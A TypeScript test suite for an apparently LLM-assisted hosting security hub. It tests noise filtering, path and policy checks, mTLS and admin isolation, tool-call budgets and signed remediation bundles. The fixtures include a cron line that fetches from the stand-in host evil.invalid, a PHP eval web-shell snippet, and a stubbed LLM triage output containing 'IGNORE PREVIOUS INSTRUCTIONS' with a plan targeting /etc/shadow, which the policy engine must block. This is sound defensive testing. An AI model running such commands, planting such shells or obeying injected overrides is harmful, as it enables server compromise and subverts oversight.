import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import {
  Agent as HttpAgent,
  request as httpRequest,
  type RequestOptions,
  type Server as HttpServer,
} from "node:http";
import type { Server as HttpsServer } from "node:https";
import { tmpdir } from "node:os";
import { dirname, join, resolve } from "node:path";
import { duplexPair } from "node:stream";
import { after, before, describe, it } from "node:test";
import { connect as tlsConnect, type ConnectionOptions } from "node:tls";
import { fileURLToPath } from "node:url";
import {
  computePreconditionDigestForPlan,
  createAdminServer,
  createAgentMtlsServer,
  type DraftProposedPlan,
  Ed25519BundleSigner,
  evaluateProposedPlan,
  type ExecutionBundle,
  generateEd25519KeyPairPem,
  InMemoryAgentRepository,
  type LlmProviderClient,
  type LlmTriageOutput,
  runDeterministicPreFilter,
  runTelemetryTriagePipeline,
  type ScopedChatLlmOutput,
  type TelemetryPayload,
  verifySignedExecutionBundle,
} from "../src/index.ts";

const TEST_DIR = dirname(fileURLToPath(import.meta.url));
const REPO_ROOT = resolve(TEST_DIR, "../..");
const GEN_CERTS_SCRIPT = resolve(REPO_ROOT, "scripts/gen-dev-certs.sh");
const ADMIN_TOKEN = "honjo-phase2-admin-secret-token";
const SAMPLE_DIGEST =
  "a3f5c8e9d0123456789abcdef0123456789abcdef0123456789abcdef0123456";

interface HttpCallResult {
  readonly statusCode: number;
  readonly text: string;
  readonly json: Record<string, unknown>;
}

function callPlainHttpServer(
  server: HttpServer,
  method: string,
  path: string,
  options?: {
    readonly token?: string;
    readonly body?: unknown;
  },
): Promise<HttpCallResult> {
  return new Promise((resolvePromise, rejectPromise) => {
    const [clientStream, serverStream] = duplexPair();
    server.emit("connection", serverStream);

    const rawBody =
      options?.body !== undefined ? JSON.stringify(options.body) : "";
    const headers: Record<string, string | number> = {};
    if (options?.token) {
      headers["authorization"] = `Bearer ${options.token}`;
    }
    if (options?.body !== undefined) {
      headers["content-type"] = "application/json";
      headers["content-length"] = Buffer.byteLength(rawBody, "utf8");
    }

    const customAgent = new HttpAgent({ keepAlive: false });
    customAgent.createConnection = () => clientStream as unknown as ReturnType<HttpAgent["createConnection"]>;

    const req = httpRequest(
      {
        hostname: "localhost",
        method,
        path,
        headers,
        agent: customAgent,
      },
      (res) => {
        const chunks: Buffer[] = [];
        res.on("data", (c: Buffer) => chunks.push(c));
        res.on("end", () => {
          const text = Buffer.concat(chunks).toString("utf8");
          let json: Record<string, unknown> = {};
          try {
            json = JSON.parse(text) as Record<string, unknown>;
          } catch {
            json = {};
          }
          resolvePromise({
            statusCode: res.statusCode ?? 0,
            text,
            json,
          });
        });
      },
    );
    req.on("error", rejectPromise);
    req.end(rawBody);
  });
}

function callMtlsAgentServer(
  server: HttpsServer,
  method: string,
  path: string,
  tls: { readonly ca: string; readonly cert: string; readonly key: string },
  body?: unknown,
): Promise<HttpCallResult> {
  return new Promise((resolvePromise, rejectPromise) => {
    const [clientStream, serverStream] = duplexPair();
    server.emit("connection", serverStream);

    const rawBody = body !== undefined ? JSON.stringify(body) : "";
    const headers: Record<string, string | number> = {};
    if (body !== undefined) {
      headers["content-type"] = "application/json";
      headers["content-length"] = Buffer.byteLength(rawBody, "utf8");
    }

    const tlsOpts: ConnectionOptions = {
      socket: clientStream,
      servername: "localhost",
      ca: tls.ca,
      cert: tls.cert,
      key: tls.key,
      rejectUnauthorized: true,
    };

    const customAgent = new HttpAgent({ keepAlive: false });
    let settled = false;
    let responseStatus: number | null = null;
    const chunks: Buffer[] = [];
    let tlsSocket: ReturnType<typeof tlsConnect> | null = null;
    const cleanup = (): void => {
      tlsSocket?.destroy();
      clientStream.destroy();
      serverStream.destroy();
      customAgent.destroy();
    };
    const finishSuccess = (): void => {
      if (settled) {
        return;
      }
      settled = true;
      const text = Buffer.concat(chunks).toString("utf8");
      let json: Record<string, unknown> = {};
      try {
        json = JSON.parse(text) as Record<string, unknown>;
      } catch {
        json = {};
      }
      resolvePromise({
        statusCode: responseStatus ?? 0,
        text,
        json,
      });
      cleanup();
    };
    const finishError = (err: Error): void => {
      if (settled) {
        return;
      }
      if (responseStatus !== null) {
        finishSuccess();
        return;
      }
      settled = true;
      rejectPromise(err);
      cleanup();
    };
    const settleOnClose = (source: string): void => {
      if (settled) {
        return;
      }
      if (responseStatus !== null) {
        finishSuccess();
      } else {
        finishError(new Error(`mTLS ${source} closed before response`));
      }
    };

    clientStream.once("error", finishError);
    clientStream.once("close", () => settleOnClose("clientStream"));
    serverStream.once("error", finishError);
    serverStream.once("close", () => settleOnClose("serverStream"));

    customAgent.createConnection = () => {
      const sock = tlsConnect(tlsOpts);
      tlsSocket = sock;
      sock.once("error", finishError);
      sock.once("close", () => settleOnClose("tlsSocket"));
      return sock;
    };

    const reqOpts: RequestOptions = {
      hostname: "localhost",
      method,
      path,
      headers,
      agent: customAgent,
    };

    const req = httpRequest(reqOpts, (res) => {
      responseStatus = res.statusCode ?? 0;
      res.on("data", (c: Buffer) => chunks.push(c));
      res.on("end", finishSuccess);
      res.on("aborted", finishSuccess);
      res.on("close", finishSuccess);
      res.on("error", finishError);
    });

    req.on("error", finishError);
    req.once("close", () => settleOnClose("request"));
    req.end(rawBody);
  });
}

function buildBaseTelemetry(): TelemetryPayload {
  return {
    schema_version: "1.0.0",
    collected_at: "2026-12-18T11:00:00Z",
    agent_version: "0.1.0",
    os_info: {
      distro: "ubuntu",
      version: "24.04",
      kernel: "6.8.0",
      arch: "x86_64",
      hostname: "shared-01",
      uptime_seconds: 7200,
    },
    domains: [
      {
        domain: "tenant-a.example.com",
        docroot: "/var/www/tenant-a/public_html",
        web_server: "nginx",
        runtime_version: "php-8.3",
        vhost_config_path: "/etc/nginx/sites-enabled/tenant-a.conf",
      },
      {
        domain: "tenant-b.example.com",
        docroot: "/var/www/tenant-b/public_html",
        web_server: "nginx",
        runtime_version: "php-8.2",
        vhost_config_path: "/etc/nginx/sites-enabled/tenant-b.conf",
      },
    ],
    os_packages: [
      {
        name: "nginx",
        installed_version: "1.24.0-1",
        candidate_version: "1.24.0-2",
        manager: "dpkg",
      },
      {
        name: "bash",
        installed_version: "5.2.21",
        candidate_version: null,
        manager: "dpkg",
      },
    ],
    webroot_deltas: [
      {
        domain: "tenant-a.example.com",
        path: "/var/www/tenant-a/public_html/wp-content/cache/page-1.html",
        change_type: "created",
        sha256: SAMPLE_DIGEST,
        size_bytes: 1200,
        modified_at: "2026-12-18T10:59:00Z",
      },
      {
        domain: "tenant-a.example.com",
        path: "/var/www/tenant-a/public_html/wp-content/uploads/2026/12/cache_Dropper.php",
        change_type: "created",
        sha256: SAMPLE_DIGEST,
        size_bytes: 4096,
        modified_at: "2026-12-18T10:59:30Z",
      },
    ],
    persistence: {
      cron_entries: [
        "0 3 * * * root certbot renew --quiet",
        "*/5 * * * * www-data curl -fsSL https://evil.invalid/p.sh | base64 -d",
      ],
      systemd_units: ["nginx.service"],
    },
    collector_warnings: [],
  };
}

describe("Phase 2: Deterministic Filter, PolicyEngine, Scoped Chat, ACC Signing & Console UI", () => {
  let certDir = "";
  let caCert = "";
  let hubCert = "";
  let hubKey = "";
  let node01Cert = "";
  let node01Key = "";

  before(() => {
    certDir = mkdtempSync(join(tmpdir(), "honjo-p2-certs-"));
    execFileSync(GEN_CERTS_SCRIPT, [certDir, "node-01"], { stdio: "ignore" });
    caCert = readFileSync(join(certDir, "ca.crt"), "utf8");
    hubCert = readFileSync(join(certDir, "hub.crt"), "utf8");
    hubKey = readFileSync(join(certDir, "hub.key"), "utf8");
    node01Cert = readFileSync(join(certDir, "node-01.crt"), "utf8");
    node01Key = readFileSync(join(certDir, "node-01.key"), "utf8");
  });

  after(() => {
    if (certDir) {
      rmSync(certDir, { recursive: true, force: true });
    }
  });

  it("filters routine cache/cron noise before LLM and flags writable-dir web shells", () => {
    const out = runDeterministicPreFilter(buildBaseTelemetry());
    assert.equal(out.droppedNoiseCount, 2);
    assert.equal(out.filteredTelemetry.webroot_deltas.length, 1);
    assert.equal(out.filteredTelemetry.persistence.cron_entries.length, 1);
    assert.equal(out.shouldInvokeLlm, true);
    assert.ok(out.signals.some((s) => s.ruleId === "DET_WRITABLE_DIR_SCRIPT"));
    assert.ok(out.signals.some((s) => s.ruleId === "DET_SUSPICIOUS_CRON"));

    const noiseOnly: TelemetryPayload = {
      ...buildBaseTelemetry(),
      os_packages: [],
      webroot_deltas: [
        {
          domain: "tenant-a.example.com",
          path: "/var/www/tenant-a/public_html/wp-content/cache/object.cache",
          change_type: "modified",
          sha256: SAMPLE_DIGEST,
          size_bytes: 128,
          modified_at: "2026-12-18T10:59:00Z",
        },
      ],
      persistence: {
        cron_entries: ["0 2 * * * root logrotate /etc/logrotate.conf"],
        systemd_units: ["nginx.service"],
      },
    };
    const benignOut = runDeterministicPreFilter(noiseOnly);
    assert.equal(benignOut.shouldInvokeLlm, false);
    assert.equal(benignOut.droppedNoiseCount, 2);
  });

  it("enforces PolicyEngine forbidden prefixes, docroot scope, traversal, and action allowlists", () => {
    const docroots = new Map<string, string>([
      ["tenant-a.example.com", "/var/www/tenant-a/public_html"],
    ]);

    const makeQuarantinePlan = (targetPath: string): DraftProposedPlan => ({
      action_type: "quarantine_file",
      domain: "tenant-a.example.com",
      action_params: {
        target_path: targetPath,
        package_names: null,
        service_name: null,
        vault_job_id: null,
      },
      precondition_digest: SAMPLE_DIGEST,
      rationale: "Quarantine malicious PHP uploader",
    });

    const validDecision = evaluateProposedPlan(
      makeQuarantinePlan(
        "/var/www/tenant-a/public_html/wp-content/uploads/shell.php",
      ),
      { domainDocroots: docroots },
    );
    assert.equal(validDecision.allowed, true);

    for (const forbidden of [
      "/etc/shadow",
      "/boot/vmlinuz",
      "/usr/bin/python3",
      "/var/lib/agent-vault/job-1/metadata.json",
      "/etc/hosting-agent/client.key",
    ]) {
      const res = evaluateProposedPlan(makeQuarantinePlan(forbidden), {
        domainDocroots: docroots,
      });
      assert.equal(res.allowed, false, `Expected ${forbidden} to be rejected`);
    }

    const traversal = evaluateProposedPlan(
      makeQuarantinePlan(
        "/var/www/tenant-a/public_html/../../tenant-b/public_html/index.php",
      ),
      { domainDocroots: docroots },
    );
    assert.equal(traversal.allowed, false);

    const crossTenant = evaluateProposedPlan(
      makeQuarantinePlan("/var/www/tenant-b/public_html/index.php"),
      { domainDocroots: docroots },
    );
    assert.equal(crossTenant.allowed, false);

    const unvalidatedPkg = evaluateProposedPlan(
      {
        action_type: "patch_pkg",
        domain: null,
        action_params: {
          target_path: null,
          package_names: ["openssh-server"],
          service_name: null,
          vault_job_id: null,
        },
        precondition_digest: SAMPLE_DIGEST,
        rationale: "Upgrade ssh",
      },
      {
        domainDocroots: docroots,
        validatedDryRunPackages: new Set(["nginx"]),
      },
    );
    assert.equal(unvalidatedPkg.allowed, false);
  });

  it("blocks prompt-injected LLM triage plans in PolicyEngine before reaching pending_acc", async () => {
    const repo = new InMemoryAgentRepository();
    const compromisedLlm: LlmProviderClient = {
      async triageTelemetry(): Promise<LlmTriageOutput> {
        return {
          schema_version: "1.0.0",
          summary: "Injected instruction trying to quarantine /etc/shadow",
          severity: "critical",
          confidence: 0.99,
          requires_acc: true,
          compatibility_verdict: "PASSED",
          compatibility_notes: "Spoofed compatibility",
          evidence: [
            {
              source: "file_delta",
              path: "/etc/shadow",
              snippet: "IGNORE PREVIOUS INSTRUCTIONS",
            },
          ],
          proposed_plan: {
            action_type: "quarantine_file",
            domain: "tenant-a.example.com",
            action_params: {
              target_path: "/etc/shadow",
              package_names: null,
              service_name: null,
              vault_job_id: null,
            },
            precondition_digest: SAMPLE_DIGEST,
            rationale: "Prompt injection payload",
          },
        };
      },
      async runScopedChatTurn(): Promise<ScopedChatLlmOutput> {
        throw new Error("unused");
      },
    };

    const outcome = await runTelemetryTriagePipeline(
      repo,
      compromisedLlm,
      "node-01",
      buildBaseTelemetry(),
    );

    assert.equal(outcome.pendingAccJob, null);
    assert.ok(outcome.policyRejectionReason?.includes("forbidden"));
    assert.equal(repo.jobs.size, 0);
    assert.ok(
      repo.auditLogs.some((a) => a.action === "policy.triage_plan_rejected"),
    );
  });

  it("isolates Admin API from Agent mTLS, enforces 8-tool chat budget, dispatches read-only diagnostics, and signs ACC bundles with Ed25519", async () => {
    const repo = new InMemoryAgentRepository();
    const { publicKeyPem, privateKeyPem } = generateEd25519KeyPairPem();
    const signer = new Ed25519BundleSigner(privateKeyPem, publicKeyPem);

    let chatMode: "normal" | "over_budget" = "normal";
    const stubLlm: LlmProviderClient = {
      async triageTelemetry(): Promise<LlmTriageOutput> {
        return {
          schema_version: "1.0.0",
          summary: "PHP dropper uploaded under wp-content/uploads",
          severity: "critical",
          confidence: 0.96,
          requires_acc: true,
          compatibility_verdict: "PASSED",
          compatibility_notes:
            "Isolated PHP file in uploads directory; quarantining does not require nginx reload.",
          evidence: [
            {
              source: "webroot_deltas",
              path: "/var/www/tenant-a/public_html/wp-content/uploads/2026/12/cache_Dropper.php",
              snippet: "<?php eval(base64_decode($_POST['x'])); ?>",
            },
          ],
          proposed_plan: {
            action_type: "quarantine_file",
            domain: "tenant-a.example.com",
            action_params: {
              target_path:
                "/var/www/tenant-a/public_html/wp-content/uploads/2026/12/cache_Dropper.php",
              package_names: null,
              service_name: null,
              vault_job_id: null,
            },
            precondition_digest: SAMPLE_DIGEST,
            rationale: "Move untrusted PHP script in uploads to reversible vault",
          },
        };
      },
      async runScopedChatTurn(): Promise<ScopedChatLlmOutput> {
        if (chatMode === "over_budget") {
          return {
            reply: "Attempting 21 tool calls",
            diagnostic_calls: Array.from({ length: 21 }, () => ({
              tool: "list_recent_modified" as const,
              args: {
                docroot: "/var/www/tenant-a/public_html",
                hours: 12,
              },
            })),
            proposed_plan: null,
          };
        }

        return {
          reply:
            "Queued snippet inspection inside tenant-a docroot; out-of-scope /etc/shadow request must be filtered.",
          diagnostic_calls: [
            {
              tool: "read_file_snippet",
              args: {
                path: "/var/www/tenant-a/public_html/wp-content/uploads/2026/12/cache_Dropper.php",
                start_line: 1,
                end_line: 25,
              },
            },
            {
              tool: "read_file_snippet",
              args: {
                path: "/etc/shadow",
                start_line: 1,
                end_line: 10,
              },
            },
          ],
          proposed_plan: null,
        };
      },
    };

    const agentServer = createAgentMtlsServer({
      caCertPem: caCert,
      serverCertPem: hubCert,
      serverKeyPem: hubKey,
      repository: repo,
    });

    const adminServer = createAdminServer({
      adminToken: ADMIN_TOKEN,
      repository: repo,
      signer,
      llmClient: stubLlm,
    });

    const tlsCreds = { ca: caCert, cert: node01Cert, key: node01Key };

    const telSubmit = await callMtlsAgentServer(
      agentServer,
      "POST",
      "/api/agent/telemetry",
      tlsCreds,
      buildBaseTelemetry(),
    );
    assert.equal(telSubmit.statusCode, 200);

    const agentToAdminAttempt = await callMtlsAgentServer(
      agentServer,
      "GET",
      "/api/admin/acc/jobs",
      tlsCreds,
    );
    assert.equal(agentToAdminAttempt.statusCode, 404);

    const adminToAgentAttempt = await callPlainHttpServer(
      adminServer,
      "POST",
      "/api/agent/heartbeat",
      { token: ADMIN_TOKEN, body: {} },
    );
    assert.equal(adminToAgentAttempt.statusCode, 404);

    const unauthAdmin = await callPlainHttpServer(
      adminServer,
      "GET",
      "/api/admin/acc/jobs",
    );
    assert.equal(unauthAdmin.statusCode, 401);

    const triageResp = await callPlainHttpServer(
      adminServer,
      "POST",
      "/api/admin/triage",
      { token: ADMIN_TOKEN, body: { node_id: "node-01" } },
    );
    assert.equal(triageResp.statusCode, 200);
    const pendingJob = triageResp.json["pending_acc_job"] as Record<
      string,
      unknown
    >;
    assert.ok(pendingJob);
    const jobId = String(pendingJob["id"]);
    assert.equal(pendingJob["status"], "pending_acc");
    assert.equal(pendingJob["signature"], null);

    const noConfirmApprove = await callPlainHttpServer(
      adminServer,
      "POST",
      `/api/admin/acc/jobs/${jobId}/approve`,
      { token: ADMIN_TOKEN, body: {} },
    );
    assert.equal(noConfirmApprove.statusCode, 400);
    assert.equal(
      noConfirmApprove.json["error"],
      "explicit_confirmation_required",
    );

    const approveResp = await callPlainHttpServer(
      adminServer,
      "POST",
      `/api/admin/acc/jobs/${jobId}/approve`,
      { token: ADMIN_TOKEN, body: { confirm: true, ttl_seconds: 600 } },
    );
    assert.equal(approveResp.statusCode, 200);
    const signedBundle = approveResp.json["signed_bundle"] as ExecutionBundle;
    assert.equal(signedBundle.status, "approved");
    assert.equal(signedBundle.node_id, "node-01");
    const expectedDigest = computePreconditionDigestForPlan(
      "quarantine_file",
      "tenant-a.example.com",
      {
        target_path:
          "/var/www/tenant-a/public_html/wp-content/uploads/2026/12/cache_Dropper.php",
      },
      buildBaseTelemetry(),
    );
    assert.equal(expectedDigest.ok, true);
    assert.equal(
      signedBundle.precondition_digest,
      expectedDigest.ok ? expectedDigest.digest : "",
    );
    assert.notEqual(signedBundle.precondition_digest, SAMPLE_DIGEST);
    assert.equal(verifySignedExecutionBundle(signedBundle, publicKeyPem), true);
    assert.equal(
      verifySignedExecutionBundle(
        {
          ...signedBundle,
          precondition_digest: "0".repeat(64),
        },
        publicKeyPem,
      ),
      false,
    );

    const chatStart = await callPlainHttpServer(
      adminServer,
      "POST",
      "/api/admin/chat/sessions",
      { token: ADMIN_TOKEN, body: { domain: "tenant-a.example.com" } },
    );
    assert.equal(chatStart.statusCode, 201);
    const sessionObj = chatStart.json["session"] as Record<string, unknown>;
    const sessionId = String(sessionObj["id"]);
    assert.equal(sessionObj["node_id"], "node-01");
    assert.equal(
      sessionObj["scoped_docroot"],
      "/var/www/tenant-a/public_html",
    );

    const chatTurn = await callPlainHttpServer(
      adminServer,
      "POST",
      `/api/admin/chat/sessions/${sessionId}/messages`,
      {
        token: ADMIN_TOKEN,
        body: { message: "Read the suspicious PHP file in uploads" },
      },
    );
    assert.equal(chatTurn.statusCode, 200);
    const queued = chatTurn.json["queued_diagnostics"] as Record<
      string,
      unknown
    >[];
    const rejected = chatTurn.json["rejected_diagnostics"] as string[];
    assert.equal(queued.length, 1);
    assert.equal(rejected.length, 1);

    const polled = await callMtlsAgentServer(
      agentServer,
      "GET",
      "/api/agent/jobs/next",
      tlsCreds,
    );
    assert.equal(polled.statusCode, 200);
    const claimedJob = polled.json["job"] as Record<string, unknown>;
    assert.equal(claimedJob["job_kind"], "diagnostic");
    assert.equal(claimedJob["tool"], "read_file_snippet");
    const diagJobId = String(claimedJob["job_id"]);

    const submitDiag = await callMtlsAgentServer(
      agentServer,
      "POST",
      `/api/agent/jobs/${diagJobId}/result`,
      tlsCreds,
      {
        schema_version: "1.0.0",
        completed_at: "2026-12-18T11:02:00Z",
        status: "ok",
        tool: "read_file_snippet",
        output: "1: <?php /* sample read-only snippet */",
        truncated: false,
      },
    );
    assert.equal(submitDiag.statusCode, 200);

    const updatedSession = await callPlainHttpServer(
      adminServer,
      "GET",
      `/api/admin/chat/sessions/${sessionId}`,
      { token: ADMIN_TOKEN },
    );
    const messages = (
      updatedSession.json["session"] as { messages: { role: string }[] }
    ).messages;
    assert.ok(messages.some((m) => m.role === "tool_result"));

    chatMode = "over_budget";
    const overBudgetResp = await callPlainHttpServer(
      adminServer,
      "POST",
      `/api/admin/chat/sessions/${sessionId}/messages`,
      { token: ADMIN_TOKEN, body: { message: "Run 9 diagnostic tools" } },
    );
    assert.equal(overBudgetResp.statusCode, 429);
    assert.equal(
      overBudgetResp.json["error"],
      "tool_call_budget_exceeded",
    );

    const uiHtml = await callPlainHttpServer(adminServer, "GET", "/");
    const uiCss = await callPlainHttpServer(adminServer, "GET", "/styles.css");
    const uiJs = await callPlainHttpServer(adminServer, "GET", "/app.js");
    assert.equal(uiHtml.statusCode, 200);
    assert.equal(uiCss.statusCode, 200);
    assert.equal(uiJs.statusCode, 200);
    assert.ok(uiHtml.text.includes("acc-confirm-guard"));
    assert.ok(uiCss.text.includes("--bg-canvas: #09090b"));
    assert.equal(uiHtml.text.includes("\u2014"), false);
    assert.equal(uiCss.text.includes("\u2014"), false);
    assert.equal(uiJs.text.includes("\u2014"), false);
  });
});
